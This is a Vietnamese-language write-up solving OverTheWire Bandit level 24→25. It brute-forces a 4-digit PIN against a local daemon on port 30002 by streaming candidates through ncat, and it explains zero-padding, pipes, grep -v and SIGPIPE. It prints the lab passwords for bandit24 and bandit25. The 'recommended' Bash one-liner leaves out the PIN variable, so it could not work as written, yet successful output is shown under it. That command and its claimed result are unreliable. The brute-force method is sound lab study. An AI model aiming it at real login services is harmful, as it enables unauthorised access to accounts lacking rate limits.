# Writeup: Bandit Level 24 → Level 25

## Objective
Lấy mật khẩu của cấp độ tiếp theo (`bandit25`).
Một tiến trình daemon đang lắng nghe trên cổng `30002` (truy cập qua `localhost`), yêu cầu người dùng cung cấp mật khẩu hiện tại của `bandit24` kèm theo một mã PIN bí mật gồm 4 chữ số (trong khoảng từ `0000` đến `9999`), ngăn cách bởi một dấu cách.
Cần thực hiện kỹ thuật vét cạn (brute-force) toàn bộ 10.000 khả năng mã PIN trên cùng một phiên kết nối mạng duy nhất để tìm ra mã PIN chính xác và nhận mật khẩu của `bandit25`.

---

## Deep Dive: Phân Tích Toàn Bộ Kiến Thức & Câu Hỏi Cốt Lõi

### 1. Phân tích dịch vụ xác thực mã PIN tại cổng 30002
- **Định dạng nhận vào:** `<bandit24_password> <pincode>\n`
  - Ví dụ: `hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv 1234`
  - Hai thành phần bắt buộc phải ngăn cách bởi duy nhất **một dấu cách** và kết thúc bằng ký tự xuống dòng `\n`.
- **Đặc tính kết nối TCP:**
  - Dịch vụ cho phép duy trì một phiên kết nối TCP duy nhất và nhận dữ liệu liên tục (streaming input).
  - Không bắt buộc ngắt kết nối sau mỗi lần nhập sai. Đây chính là điểm mấu chốt cho phép vét cạn ở tốc độ mạng loopback cực cao (hàng ngàn lượt thử mỗi giây).
- **Cơ chế phản hồi:**
  - Nếu mã PIN sai: Trả về dòng thông báo `Wrong! Please enter the correct current password and pincode. Try again.`
  - Nếu mã PIN đúng: Trả về thông báo thành công `Correct!` kèm mật khẩu của `bandit25`:
    `The password of user bandit25 is <password>`
    và ngay lập tức đóng kết nối (close socket).

### 2. Sự khác biệt cốt lõi giữa `{0000..9999}` và `{0..9999}` (Brace Expansion & Zero-Padding)
Đây là chi tiết mang tính quyết định thành bại của quá trình giải bài:

#### Cơ chế Brace Expansion của Bash:
- Khi viết `{0..9999}`, giá trị bắt đầu là `0` (1 chữ số). Bash hiểu đây là dãy đếm số học thông thường:
  `0, 1, 2, ... 9, 10, ... 99, 100, ... 999, 1000, ... 9999`
  Các số nhỏ hơn 1000 có độ dài biến thiên từ 1 đến 3 chữ số.
- Khi viết `{0000..9999}`, giá trị bắt đầu là `0000` (4 chữ số). Bash tự động nhận diện độ rộng yêu cầu và kích hoạt cơ chế đệm số `0` ở đầu (**Zero-Padding**):
  `0000, 0001, 0002, ... 0099, 0100, ... 0999, 1000, ... 9999`
  Tất cả 10.000 phần tử đều được đảm bảo có đúng 4 ký tự.

#### Bản chất so sánh chuỗi (String Comparison) vs So sánh số:
- Máy chủ kiểm tra mã PIN dưới dạng chuỗi ký tự cố định 4 ký tự, không phải giá trị số học.
- Chuỗi `"0042"` hoàn toàn khác với chuỗi `"42"`. Giống như mã PIN thẻ ATM, nếu mã PIN là `0123`, nhập `123` hệ thống sẽ từ chối.
- **Hậu quả nếu dùng `{0..9999}`**: Nếu mã PIN bí mật của hệ thống ngẫu nhiên rơi vào khoảng từ `0000` đến `0999` (chiếm 10% xác suất), các chuỗi gửi lên sẽ bị thiếu ký tự và server báo lỗi `Wrong!`. Cuộc tấn công sẽ bị trượt và thất bại hoàn toàn.

### 3. Cú pháp định dạng chuỗi trong Python: `{i}` vs `{i:04d}`
Khi lập trình sinh mã PIN bằng Python f-string:
- **`{i}` (Mặc định)**: Chỉ chuyển giá trị số của `i` thành chuỗi ký tự (`0` thành `"0"`, `42` thành `"42"`).
- **`{i:04d}` (Định dạng Zero-Padding)**:
  - `{` và `}`: Bao quanh biểu thức Python.
  - `i`: Tên biến chứa giá trị số nguyên.
  - `:`: Ký tự phân cách báo hiệu bắt đầu quy tắc định dạng (**Format Specifier**).
  - `0`: Ký tự dùng để bù/đệm vào vị trí trống (thay vì dùng khoảng trắng mặc định).
  - `4`: Độ rộng tối thiểu bắt buộc của chuỗi (Minimum Width = 4).
  - `d`: Định dạng cho kiểu số nguyên hệ thập phân (**Decimal Integer**).

| Biến `i` | `{i}` (Mặc định) | `{i:04d}` (Định dạng) | Giải thích |
| :---: | :---: | :---: | :--- |
| `5` | `"5"` *(1 ký tự)* | `"0005"` *(4 ký tự)* | Tự động bù 3 số 0 ở đầu |
| `42` | `"42"` *(2 ký tự)* | `"0042"` *(4 ký tự)* | Tự động bù 2 số 0 ở đầu |
| `350` | `"350"` *(3 ký tự)* | `"0350"` *(4 ký tự)* | Tự động bù 1 số 0 ở đầu |
| `1234` | `"1234"` *(4 ký tự)* | `"1234"` *(4 ký tự)* | Đã đủ 4 ký tự, giữ nguyên |

> **Phương thức thay thế tương đương**: `str(i).zfill(4)` cũng trả về kết quả bù số 0 tương tự.

---

### 4. Cơ chế hoạt động của đường ống Pipeline (`|`) trong Linux
- **Khái niệm**: Ký tự đường ống `|` chuyển toàn bộ luồng xuất chuẩn (`stdout`) của tiến trình bên trái làm luồng nhập chuẩn (`stdin`) cho tiến trình bên phải mà không cần lưu trung gian ra đĩa.
- **Tại sao Pipeline nhanh gấp hàng ngàn lần?**
  - Nếu chạy 10.000 lệnh `nc` riêng lẻ trong vòng lặp (`for pin ...; do echo ... | nc ...; done`), hệ điều hành phải thực hiện 10.000 lần bắt tay 3 bước TCP (3-way handshake) và 10.000 lần đóng kết nối (FIN/ACK). Quá trình này sẽ mất từ 15 đến 30 phút và có thể bị nghẽn cổng mạng.
  - Với một đường ống duy nhất, toàn bộ 10.000 dòng được truyền trực tiếp qua bộ đệm pipe buffer trong nhân Linux (Kernel space) trên một kết nối TCP duy nhất, toàn bộ quá trình chỉ mất từ 1 đến 2 giây!

### 5. Kỹ thuật lọc ngược dữ liệu với `grep -v "Wrong"`
- **Vấn đề**: Khi gửi 10.000 mã PIN, sẽ có 9.999 lần server trả về thông báo lỗi:
  `Wrong! Please enter the correct current password and pincode. Try again.`
  Nếu in toàn bộ ra màn hình, 9.999 dòng lỗi sẽ làm tràn bộ nhớ đệm terminal và cuốn trôi dòng thông báo mật khẩu thành công.
- **Giải pháp**: Tùy chọn `-v` (*invert-match*) của lệnh `grep` đảo ngược quy tắc tìm kiếm thông thường. Thay vì tìm dòng có chữ `"Wrong"`, nó **chỉ giữ lại những dòng KHÔNG chứa chữ "Wrong"**.
- **Kết quả**: 9.999 dòng thông báo lỗi bị loại bỏ hoàn toàn, trên terminal chỉ xuất hiện duy nhất banner mở đầu và dòng mật khẩu thành công `Correct!`.

---

### 6. Bản chất lỗi `BrokenPipeError: [Errno 32] Broken pipe` và tín hiệu `SIGPIPE`
Khi chạy bằng kịch bản Python:
```text
Traceback (most recent call last):
  File "<stdin>", line 1, in <module>
BrokenPipeError: [Errno 32] Broken pipe
Exception ignored while flushing sys.stdout:
BrokenPipeError: [Errno 32] Broken pipe
```

#### Nguyên nhân sâu xa ở tầng hệ điều hành:
1. Khi máy chủ tìm thấy mã PIN chính xác, nó in ra dòng `Correct!` kèm mật khẩu rồi **chủ động đóng socket TCP** phía server.
2. Lệnh `ncat` phát hiện kết nối mạng bị ngắt nên tiến trình `ncat` lập tức thoát (terminate).
3. Khi `ncat` thoát, đầu đọc (*read end*) của đường ống Linux pipe bị đóng lại.
4. Trong khi đó, tiến trình `python3` ở đầu ghi (*write end*) vẫn đang chạy vòng lặp và tiếp tục gọi lệnh `print()` để ghi dữ liệu còn lại vào một đường ống không còn ai đọc.
5. Nhân hệ điều hành Linux phát hiện hành vi ghi vào đường ống đã đóng nên gửi tín hiệu **`SIGPIPE` (Signal 13)** tới tiến trình Python.
6. Python nhận tín hiệu này và quăng ra ngoại lệ `BrokenPipeError: [Errno 32] Broken pipe`.

#### Vì sao Bash không báo lỗi này?
Bash tự động bắt và xử lý tín hiệu `SIGPIPE` một cách âm thầm (silent exit), tự động kết thúc vòng lặp mà không in thông báo lỗi ra màn hình. Do đó lỗi `BrokenPipeError` trong Python không phải là lỗi sai cú pháp, mà là **bằng chứng cho thấy quá trình xác thực đã thành công và server đã ngắt kết nối**!

---

## Common Pitfalls: Các Lỗi Thực Tế Đã Gặp Phải

| STT | Lỗi gặp phải | Nguyên nhân gốc rễ | Cách khắc phục |
| :---: | :--- | :--- | :--- |
| **1** | Server liên tục báo `Wrong!` dù mã PIN đúng | Quên dấu cách giữa mật khẩu và PIN (`<password><pin>`) hoặc gửi PIN thiếu số `0` ở đầu do dùng `{0..9999}` hoặc `{i}`. | Đảm bảo định dạng chuẩn: có dấu cách phân cách và dùng `{0000..9999}` hoặc `{i:04d}`. |
| **2** | Màn hình terminal bị đơ và cuộn vô tận | Không dùng `grep -v "Wrong"`, khiến 9.999 dòng lỗi tràn ngập màn hình, che mất đáp án `Correct!`. | Thêm `| grep -v "Wrong"` vào cuối chuỗi pipeline để lọc sạch các dòng lỗi. |
| **3** | Lỗi `BrokenPipeError: [Errno 32]` khi dùng Python | Server đóng kết nối ngay sau khi tìm thấy PIN đúng, khiến pipe bị ngắt trong khi Python vẫn đang in tiếp. | Hiểu đây là hiện tượng bình thường báo hiệu thành công; có thể dùng `try ... except BrokenPipeError:` nếu muốn giấu lỗi. |
| **4** | Tốc độ quét cực kỳ chậm (chờ nhiều phút) | Chạy lệnh `nc` riêng lẻ trong từng vòng lặp thay vì mở 1 kết nối duy nhất và đẩy dữ liệu qua pipe. | Sử dụng cấu trúc `(vòng lặp) | nc` để toàn bộ 10.000 dòng được truyền qua một kết nối mạng duy nhất. |

---

## Step-by-Step Solution: Các Cách Khai Thác Hoàn Chỉnh

### 1. Đăng nhập vào tài khoản Bandit 24
```bash
ssh bandit24@bandit.labs.overthewire.org -p 2220
```
*Mật khẩu:* `hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv`

---

### 2. Thử nghiệm kết nối kiểm tra dịch vụ cổng 30002
Kiểm tra phản hồi của dịch vụ trước khi tấn công:
```bash
ncat localhost 30002
```
Nhập thử mật khẩu kèm mã PIN sai để quan sát quy luật phản hồi:
```text
I am the pincode checker for user bandit25. Please enter the password for user bandit24 and the secret pincode on a single line, separated by a space.
hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv 1234
Wrong! Please enter the correct current password and pincode. Try again.
```
Nhấn `Ctrl + C` để ngắt kết nối.

---

### 3. Phương pháp 1: Sử dụng thuần Bash One-liner (Khuyên dùng)
Kết hợp trực tiếp vòng lặp Bash, Brace Expansion `{0000..9999}` và Pipeline:

```bash
for i in {0000..9999}; do echo "hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv "; done | ncat localhost 30002 | grep -v "Wrong"
```

**Kết quả thu được:**
```text
I am the pincode checker for user bandit25. Please enter the password for user bandit24 and the secret pincode on a single line, separated by a space.
Correct!
The password of user bandit25 is SoHfqMOEqIX2IYKVciZxvgpR9a2Djx4P
```

---

### 4. Phương pháp 2: Nhúng mã Python qua cơ chế Heredoc
Tận dụng khả năng sinh chuỗi có định dạng của Python truyền trực tiếp qua đường ống vào `ncat`:

```bash
python3 << 'EOF' | ncat localhost 30002 | grep -v "Wrong"
for i in range(10000):
    print(f"hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv {i:04d}")
EOF
```

---

### 5. Phương pháp 3: Tạo file wordlist trung gian trên đĩa (Cách quản trị chuẩn)
Tạo sẵn toàn bộ danh sách dữ liệu ra file tạm trong `/tmp`, kiểm tra số lượng dòng trước khi truyền vào socket:

```bash
# 1. Tạo thư mục tạm an toàn
mkdir -p /tmp/my_pin_lab && cd /tmp/my_pin_lab

# 2. Sinh 10.000 dòng bằng lệnh seq -w (equal width)
for pin in $(seq -w 0 9999); do
    echo "hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv $pin"
done > wordlist.txt

# 3. Kiểm tra số dòng (phải đúng 10.000 dòng)
wc -l wordlist.txt

# 4. Chuyển hướng nội dung file vào dịch vụ qua toán tử <
ncat localhost 30002 < wordlist.txt | grep -v "Wrong"
```

---

## Why It Works
1. **Lỗ hổng thiết kế dịch vụ (Lack of Rate Limiting & Account Lockout):** Dịch vụ cổng 30002 không có cơ chế giới hạn tần suất yêu cầu, không áp dụng thời gian chờ (delay/cooldown) sau các lần nhập sai, và cho phép gửi không giới hạn yêu cầu trên một phiên TCP.
2. **Kỹ thuật I/O Multiplexing & Stream Pipeline:** Việc đẩy trực tiếp dữ liệu từ `stdout` sang `stdin` của `ncat` tận dụng tối đa băng thông loopback nội bộ của Kernel, đạt tốc độ hàng nghìn lượt thử mỗi giây mà không sinh file rác.
3. **Độ chính xác về định dạng chuỗi:** Cả ba phương pháp đều đảm bảo tính toàn vẹn của mã PIN 4 chữ số có zero-padding, bao phủ 100% không gian khóa từ `0000` đến `9999`.

---

## Final Result
- **Next User:** `bandit25`
- **Next Password:** `SoHfqMOEqIX2IYKVciZxvgpR9a2Djx4P`

---

## What I Learned
- **Cơ chế Brace Expansion Zero-Padding:** Thành thạo cú pháp `{0000..9999}` trong Bash để sinh chuỗi có độ rộng cố định, phân biệt rõ ràng giữa giá trị số học và chuỗi ký tự mã định danh.
- **Sức mạnh của Unix Pipeline (`|`):** Hiểu rõ cách liên kết các tiến trình song song qua bộ đệm Kernel mà không cần ghi file tạm ra đĩa cứng, đạt hiệu năng tối đa khi kiểm thử dịch vụ mạng.
- **Kỹ thuật Invert Match (`grep -v`):** Sử dụng cờ `-v` để loại bỏ nhiễu (noise) thông tin lỗi khi thực hiện các bài toán rà quét hoặc brute-force, giữ cho đầu ra sạch sẽ.
- **Bản chất ngoại lệ `BrokenPipeError` & Tín hiệu `SIGPIPE`:** Nắm vững nguyên lý giao tiếp giữa các tiến trình (IPC) khi đầu đọc của đường ống bị đóng trước đầu ghi.
- **Định dạng chuỗi trong Python:** Sử dụng thành thạo cú pháp f-string `{i:04d}` hoặc phương thức `.zfill(4)` để xử lý bài toán mã PIN, mã OTP cố định độ dài trong lập trình bảo mật.
